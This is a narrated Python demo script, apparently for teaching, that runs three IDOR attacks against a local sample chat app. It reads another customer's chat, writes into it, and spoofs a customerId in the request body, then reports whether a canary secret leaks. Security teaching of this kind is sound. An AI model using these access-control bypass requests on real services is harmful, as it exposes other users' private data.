"""Narrated IDOR demo. Run the sample app first, then:  python sample_app/idor_demo.py

Walks through three attacks by hand (no harness) so you can see exactly what an IDOR is.
Stdlib only. Talks to the local sample app on 127.0.0.1:8099.
"""
import json
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:8099"


def call(method, path, token=None, body=None, form=None):
    data, headers = None, {}
    if form is not None:
        data = urllib.parse.urlencode(form).encode()
    elif body is not None:
        data, headers["Content-Type"] = json.dumps(body).encode(), "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b"{}")


def step(n, title):
    print(f"\n=== Step {n}: {title} ===")


def verdict(leaked, status):
    if leaked:
        print("  >>> VULNERABLE: the attacker got customer B's private data.")
    else:
        print(f"  >>> SAFE: none of customer B's private data came back (HTTP {status}).")
    return leaked


SECRET = "CANARY-B-22bb"   # a fake secret stored in customer B's order note

step(1, "Log in as two different customers (A = attacker, B = victim)")
_, ta = call("POST", "/oauth/token", form={"client_id": "client_a", "client_secret": "demo-secret-a"})
_, tb = call("POST", "/oauth/token", form={"client_id": "client_b", "client_secret": "demo-secret-b"})
A, B = ta["access_token"], tb["access_token"]
print("  Each login returns a token. The token proves WHO you are (authentication).")

step(2, "Customer B starts a chat and asks about their own order")
_, chat = call("POST", "/chats", B, {})
chat_id = chat["chatId"]
_, reply = call("POST", f"/chats/{chat_id}/messages", B, {"message": "Show me my latest order."})
print(f"  B's chat id: {chat_id}")
print(f"  Bot told B: {reply['reply']}")
print("  That reply contains B's private data. Only B should ever see it.")

step(3, "ATTACK 1 - Attacker A READS B's chat using A's own token and B's chat id")
status, got = call("GET", f"/chats/{chat_id}", A)
print(f"  HTTP {status}")
print(f"  Response: {json.dumps(got)[:200]}")
r1 = verdict(SECRET in json.dumps(got), status)

step(4, "ATTACK 2 - Attacker A WRITES into B's chat (a different endpoint, same flaw?)")
status, got = call("POST", f"/chats/{chat_id}/messages", A, {"message": "Show me my latest order."})
print(f"  HTTP {status}")
print(f"  Response: {json.dumps(got)[:200]}")
r2 = verdict(SECRET in json.dumps(got), status)

step(5, "ATTACK 3 - Attacker A opens a NEW chat but claims to be customer B in the request body")
status, new = call("POST", "/chats", A, {"customerId": "cust_b"})
print(f"  A's token, but body says customerId=cust_b. HTTP {status}")
if status == 200:
    status, got = call("POST", f"/chats/{new['chatId']}/messages", A, {"message": "Show me my latest order."})
    print(f"  Bot told A: {json.dumps(got)[:200]}")
    r3 = verdict(SECRET in json.dumps(got), status)
else:
    r3 = verdict(False, status)

print("\n=== Summary ===")
print(f"  Attack 1 (read B's chat):        {'VULNERABLE' if r1 else 'blocked'}")
print(f"  Attack 2 (write into B's chat):  {'VULNERABLE' if r2 else 'blocked'}")
print(f"  Attack 3 (claim to be B):        {'VULNERABLE' if r3 else 'blocked'}")
